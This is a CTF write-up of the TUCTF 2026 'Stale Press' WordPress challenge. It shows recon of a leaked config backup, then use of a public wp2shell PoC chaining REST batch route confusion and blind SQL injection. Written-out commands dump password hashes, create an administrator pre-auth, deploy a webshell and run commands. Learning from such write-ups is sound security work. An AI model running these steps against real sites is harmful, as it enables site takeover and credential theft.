# Stale Press

**TUCTF 2026**

**Category:** Web  
**Challenge:** Stale Press  

### Overview

Stale Press is the WordPress site of the "Rusty Rivets Robotics Club", abandoned after its volunteer webmaster, Alex, graduated. The site leaks the usual things an abandoned site leaks: a `robots.txt` pointing to a forgotten `wp-config.php.bak`, database credentials with a backstory, and an HTML comment begging Alex to update WordPress. Those details suggested several possible routes, but none was needed for the final exploit.

The challenge title pointed toward an outdated installation. The site runs **WordPress 6.9.4**, one release behind the July 2026 security release (6.9.5) that fixed **wp2shell**: an unauthenticated RCE chain in WordPress core made of **CVE-2026-63030** (route confusion in the REST batch endpoint) and **CVE-2026-60137** (SQL injection via `WP_Query`'s `author__not_in`). Using the public `0xsha/wp2shell` proof-of-concept, I confirmed the injection, dumped the users table, recognised the password-cracking path as a rabbit hole, then used the PoC's pre-auth administrator-creation and webshell to run commands as `www-data`. The flag came from a setuid helper binary on the host.

```text
Recon
    robots.txt → /wp-config.php.bak (DB pw "beepboop123", "Sam picked this one")
    REST API → mentor_kim, sam_builds;  ?author=1 → rivets_admin
    <!-- Alex: update WordPress before graduation. For real this time. -->
    core = WordPress 6.9.4, /wp-json/batch/v1 present
Dead ends
    sam_builds:beepboop123 → rejected
    admin bcrypt hashes dumped via SQLi; CPU-based crack estimate ≈ 6 days
wp2shell (CVE-2026-63030 + CVE-2026-60137)
    check → batch endpoint unauthenticated, route confusion + blind SQLi confirmed
    read  → no TUCTF{ in wp_posts / wp_options / wp_usermeta; one decoy draft "flag"
    shell → pre-auth admin → plugin webshell → uid=33(www-data)
    /readflag (setuid) → flag
```

### Reconnaissance

The home page is a stock **Twenty Twenty-Five** theme. The asset query strings expose the core version, and the raw HTML carries the webmaster's comment:

```bash
curl -sk "$BASE/" | grep -oiE '<!--.*?-->|wp-content/(plugins|themes)/[^/"'\'' ]+|ver=[0-9.]+' | sort -u
```

```text
<!-- Alex: update WordPress before graduation. For real this time. -->
ver=6.9.4
wp-content/themes/twentytwentyfive
```

`robots.txt` disclosed a backup file, which was still readable:

```text
# Alex: delete this before graduation
Disallow: /wp-config.php.bak
```

```php
// Backup from before I "fixed" the database. Delete this before graduation. -Alex
define('DB_USER', 'rivets');
define('DB_PASSWORD', 'beepboop123'); // Sam picked this one
// The admin password is not in here.
// It's on the sticky note on the soldering station. Coach Kim has the other copy.
$table_prefix = 'wp_';
```

User enumeration gave three accounts. The REST endpoint `/wp-json/wp/v2/users` lists only users with published content (`mentor_kim` id 2, `sam_builds` id 3); `/?author=1` returned an author archive titled `rivets_admin`, completing the list. `/wp-json/` exposed only core namespaces plus the core **`/batch/v1`** route , the one that matters for wp2shell.

### Investigating the misleading leads

The backup ties the DB password to Sam, so password reuse was the obvious first guess. `sam_builds:beepboop123` was rejected with *"the password you entered for the username sam_builds is incorrect"* , right username, wrong password. Everything else reachable pre-auth was empty or closed: other config backups (404), `/wp-content/uploads/` and `/xmlrpc.php` (403), no plugins, no media, no comments, no non-public posts via REST.

The exposed credentials and accessible public routes did not produce an authenticated entry point. The outdated core version remained the strongest lead. This matches the challenge name and the in-page hint.

### The vulnerability: wp2shell

The `wp2shell` chain, publicly disclosed on July 17, 2026, affects WordPress 6.9.0–6.9.4 and 7.0.0–7.0.1:

- **CVE-2026-63030 , REST batch route confusion (CVSS 9.8).** The core endpoint `/wp-json/batch/v1` lets a client bundle several REST calls into one request. It resolves and validates each sub-request in one pass, then dispatches them in a second pass. A deliberately malformed first sub-request desynchronises the two parallel arrays, so later sub-requests are dispatched through a different sub-request's matched handler and permission callback than the one they were validated against. Because the attacker controls sub-request order, they control which validated-but-wrong handler runs , bypassing the method/endpoint allow-list, including requests normally excluded by the batch endpoint restrictions.
- **CVE-2026-60137 , SQL injection in `WP_Query` (CVSS 5.9 alone).** The `author__not_in` query argument reaches an unsafe branch that interpolates it into a `post_author NOT IN (...)` clause. On its own this needs a facilitating plugin/theme in 6.8.x; chained through the batch confusion it is reachable unauthenticated in 6.9.x.

Together they give an unauthenticated attacker blind SQL read over the WordPress database, and the public PoCs extend that to administrator creation and RCE. The full chain was patched in **6.9.5 and 7.0.2**. The 6.8.x SQL injection was patched in **6.8.6**. See the [WordPress advisories](https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-ff9f-jf42-662q) and [Tenable analysis](https://www.tenable.com/blog/wp2shell-cve-2026-63030-cve-2026-60137-frequently-asked-questions-about-remote-code-execution).

I used the public [PoC by `0xsha`](https://github.com/0xsha/wp2shell) (Python standard library only). Its relevant subcommands are `check` (non-destructive fingerprint), `read` (pull data through the SQLi with presets or a custom scalar `--query`), and `shell` (pre-auth admin creation + webshell plugin → command execution).

### Confirming the chain

```bash
BASE=https://<instance>.instances.tuctf.com
python3 wp2shell.py check "$BASE"
```

```text
[*] WordPress version: 6.9.4  VULNERABLE - full RCE chain
[+] Batch endpoint reachable and unauthenticated (HTTP 207) at .../wp-json/batch/v1
[+] Route confusion ACTIVE - categories request answered by the block-renderer handler; CVE-2026-63030 confirmed.
[+] SQL injection CONFIRMED - boolean-blind differential over author__not_in (CVE-2026-60137).
[+] Time-based channel also confirmed - baseline 0.61s vs injected 3.59s.
```

### Reading the database

`read --preset users` dumped `wp_users` through the blind injection. Each value is recovered character by character, so a full dump costs well over a thousand requests (the run reported 1771). It returned the three accounts with their password hashes in the WordPress 6.8+ format:

```text
1|rivets_admin|$wp$2y$10$VCvrHy9...2owptLG
2|mentor_kim |$wp$2y$10$gthdwBA...x4IBtC8qCk2
3|sam_builds |$wp$2y$10$WwRZCfv...DcvBmjnhDYIi
```

**Cracking these is the trap.** The `$wp$2y$` format uses a WordPress password pre-hash followed by bcrypt with cost 10; the corresponding hashcat mode is 35500. On a single CPU this runs at roughly 85 H/s, so the full rockyou list across three hashes has an ETA of about six days. The top-10k list produced nothing for any of the three, and context words from the site (`beepboop123`, `rivets`, `soldering`, `rustyrivets`, …) also missed. The password-cracking route was not necessary: the SQL injection provided access to database values without any account credentials.

So I searched the database directly for the flag instead of cracking anything. A blind dump of a whole column is slow, so each query returns only the 80 characters starting at `TUCTF{`, or nothing:

```bash
python3 wp2shell.py read "$BASE" --max-length 80 --query \
  "SELECT SUBSTRING(post_content,LOCATE('TUCTF{',post_content),80) FROM wp_posts  WHERE post_content LIKE '%TUCTF{%' LIMIT 1"
python3 wp2shell.py read "$BASE" --max-length 80 --query \
  "SELECT SUBSTRING(option_value,LOCATE('TUCTF{',option_value),80) FROM wp_options WHERE option_value LIKE '%TUCTF{%' LIMIT 1"
python3 wp2shell.py read "$BASE" --max-length 80 --query \
  "SELECT SUBSTRING(meta_value,LOCATE('TUCTF{',meta_value),80) FROM wp_usermeta WHERE meta_value LIKE '%TUCTF{%' LIMIT 1"
```

All three returned empty. A sanity query (`SELECT 'ok'`) returned `ok` in 17 requests, which supported the empty results and showed the SQL-read channel was still functioning , an important check, because an earlier expired instance had returned fake empties in a single request each.

Listing non-public posts revealed one hidden record:

```bash
python3 wp2shell.py read "$BASE" --max-length 120 --query \
  "SELECT GROUP_CONCAT(CONCAT(ID,'|',post_author,'|',post_status,'|',post_type,'|',LEFT(post_title,20)) SEPARATOR ';') \
   FROM wp_posts WHERE post_status NOT IN ('publish','inherit','auto-draft')"
```

```text
9|1|draft|page|flag
```

The hidden draft page was literally titled "flag". The host provisioning script later confirmed that it was a decoy.

### From read to RCE

The searches did not locate the flag in those database fields, so I moved from the SQL-read capability to command execution on the host. The PoC's `shell` mode creates an administrator pre-auth (no hash, no crack) by abusing the same chain, then deploys a webshell plugin:

```bash
python3 wp2shell.py shell "$BASE" --cmd 'id; ls -la /; grep -rsoE "TUCTF\{[^}]+\}" /opt /var/www 2>/dev/null | head'
```

```text
[+] Administrator created: wp2_xxxx / <generated>  (borrowed admin id 1)
[+] Authenticated.
[+] Webshell: .../wp-content/plugins/wp2shell_xxxx/wp2shell_xxxx.php
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
-rws--x--x   1 flag flag 709048 Dec  2 04:13 readflag
...
/opt/ctf/seed-site.sh:TUCTF{...}
```

Two things stood out in `/`:

- **`/readflag`** , owned by user `flag`, mode `-rws--x--x`. The setuid permission lets the helper execute with its owner's effective user ID (`flag`) when invoked by the web process. This is the classic CTF "run the helper" pattern.
- The `TUCTF{...}` hit in `/opt/ctf/seed-site.sh` was literal placeholder text in the setup script, not the flag.

I then reused the administrator created by the PoC to invoke the helper, without creating another account:

```bash
python3 wp2shell.py shell "$BASE" --user '<wp2_user>' --password '<generated>' \
  --cmd '/readflag; echo "== rc=$?"; grep -n -iE "flag|readflag|draft" /opt/ctf/seed-site.sh | head'
```

```text
TUCTF{n0b0dy_upd4t3d_th3_r0b0t1cs_bl0g}
== rc=0
```

The same output confirmed the two decoys, straight from the provisioning script:

```bash
53: as_www "$WP post create --post_type=page --post_status=draft --post_title='flag' \
54:   --post_content='<p>Oh, you thought this was the flag?</p>... Sam vetoed all of them. -Alex'"
55: as_www "$WP option add rivets_flag 'Not in here either. -Alex' --autoload=no"
```

The seed script establishes that both the `flag` draft and the `rivets_flag` option were deliberate decoys.

### Exploit flow

1. Fingerprint the site as WordPress 6.9.4 and identify the core `/wp-json/batch/v1` endpoint.
2. Confirm the REST batch route confusion and the `author__not_in` blind SQL injection with `wp2shell.py check`.
3. Use the SQL read primitive to enumerate the user table and assess the password-hash detour.
4. Search posts, options, and user metadata for `TUCTF{`; verify the SQL-read channel with a control query.
5. Inspect the hidden draft page titled `flag` and recognize the planted database decoys.
6. Use the PoC's `shell` mode to create an administrator, deploy a webshell, and execute commands as `www-data`.
7. Identify `/readflag` as a setuid helper and invoke it to retrieve the flag.
8. Account for the generated administrator and webshell artifacts when finishing with the disposable instance.

### Complete exploit

I used the public [0xsha/wp2shell](https://github.com/0xsha/wp2shell) PoC to confirm the vulnerability, inspect the database, and obtain command execution. The first `shell` invocation created an administrator account; I reused those credentials for the final command.

```bash
BASE='https://<instance>.instances.tuctf.com'

python3 wp2shell.py check "$BASE"
python3 wp2shell.py read "$BASE" --preset users
python3 wp2shell.py read "$BASE" --query "SELECT 'ok'"

python3 wp2shell.py shell "$BASE" \
  --cmd 'id; ls -la /; grep -rsoE "TUCTF\{[^}]+\}" /opt /var/www 2>/dev/null | head'

python3 wp2shell.py shell "$BASE" \
  --user '<wp2_user>' --password '<generated>' \
  --cmd '/readflag; echo "== rc=$?"; grep -n -iE "flag|readflag|draft" /opt/ctf/seed-site.sh | head'
```

The final command returned:

```text
TUCTF{n0b0dy_upd4t3d_th3_r0b0t1cs_bl0g}
== rc=0
```

### Cleanup and reproducibility

The PoC's `shell` mode creates a WordPress administrator and installs a plugin webshell. Those are artifacts of the authorized challenge instance and should not be left behind. The original notes recommend checking for `wp2_*` accounts and `wp2shell_*` plugin directories, or destroying the disposable instance after completion. The writeup does not imply that a cleanup operation was executed during the recorded run.

The challenge URL was temporary, and the generated credentials change between runs. The documented command outputs and flag come from the successful challenge run.

### Evidence and reproducibility

1. `check` reported WordPress 6.9.4 vulnerable, batch endpoint HTTP 207 unauthenticated, route confusion active, SQLi confirmed on both boolean and time channels (0.61s vs 3.59s).
2. `read --preset users` returned three `$wp$2y$` hashes over 1771 requests, demonstrating arbitrary DB read.
3. A `SELECT 'ok'` control returned `ok` (17 requests), supporting the interpretation of the empty `TUCTF{` searches rather than an expired instance.
4. The only non-public post was a decoy draft titled "flag".
5. `shell` created a new administrator without requiring a pre-existing password and reached `uid=33(www-data)`.
6. `/readflag` (setuid, owner `flag`) printed `TUCTF{n0b0dy_upd4t3d_th3_r0b0t1cs_bl0g}` with exit code 0.
7. `/opt/ctf/seed-site.sh` lines 53–55 show both decoys were planted deliberately.

The instance URL changes on restart, so commands use `$BASE`. The PoC generates administrator credentials when creating an account; subsequent authenticated invocations reuse those credentials.

### Flag

```text
TUCTF{n0b0dy_upd4t3d_th3_r0b0t1cs_bl0g}
```

### Takeaway

Two lessons emerged from this challenge. The obvious one is the challenge's own joke: *nobody updated the robotics blog*. A single missed core update (6.9.4 → 6.9.5) left a default WordPress installation susceptible to a pre-authentication RCE chain. Core-only is not safe by default when core itself is a release behind a critical advisory.

The second lesson is about not taking the bait. The site was dense with plausible-but-wrong paths: leaked DB credentials, a "Sam picked this one" password hint, an admin "sticky note" story, crackable hashes, a draft page literally named "flag", and a `rivets_flag` option. Each one invites hours of effort. The SQL injection made password recovery unnecessary, but the flag was not found in the database fields I inspected. Recognizing the bcrypt crack as an inefficient detour, verifying empty results with a control query, and following the privilege boundary to the setuid binary were what turned a confirmed vulnerability into the flag.
